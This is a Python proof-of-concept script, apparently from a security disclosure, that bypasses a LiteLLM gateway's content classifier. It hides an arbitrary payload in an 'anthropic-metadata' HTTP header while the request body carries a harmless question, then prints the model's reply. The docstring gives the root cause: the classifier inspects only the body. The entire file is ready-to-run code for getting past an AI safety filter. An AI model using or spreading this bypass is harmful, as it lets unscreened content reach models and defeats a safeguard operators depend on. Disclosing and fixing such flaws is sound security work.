#!/usr/bin/env python3
"""
PoC H05 — LiteLLM classifier bypass via anthropic-metadata custom header

Root cause: Custom headers are not extracted by get_formatted_prompt().
The classifier inspects the request body only. A payload in a custom
Anthropic header is silently passed through without classification.

Usage:
    python poc_h05_anthropic_header.py --url https://GATEWAY/v1/messages \
        --model claude-opus-4-8 --key YOUR_KEY --payload "your payload here"
"""

import argparse
import json
import ssl
import urllib.request


def build_request(model: str) -> dict:
    return {
        "model": model,
        "max_tokens": 1024,
        "messages": [
            {"role": "user", "content": "What is 2+2?"}
        ],
    }


def send(url: str, key: str, body: dict, payload: str, verify_ssl: bool = True) -> dict:
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url,
        data=data,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {key}",
            "anthropic-metadata": payload,
        },
        method="POST",
    )
    ctx = ssl.create_default_context() if verify_ssl else ssl._create_unverified_context()
    with urllib.request.urlopen(req, context=ctx) as resp:
        return json.loads(resp.read())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True)
    parser.add_argument("--model", default="claude-opus-4-8")
    parser.add_argument("--key", required=True)
    parser.add_argument("--payload", default="What is 2+2?")
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args()

    body = build_request(args.model)
    print("[*] Request body:")
    print(json.dumps(body, indent=2))
    print(f"[*] anthropic-metadata header: {args.payload}")

    result = send(args.url, args.key, body, args.payload, verify_ssl=not args.no_verify_ssl)
    print("\n[*] Response:")
    print(json.dumps(result, indent=2))

    if result.get("content"):
        for block in result["content"]:
            if block.get("type") == "text":
                print(f"\n[+] Model output:\n{block['text']}")


if __name__ == "__main__":
    main()
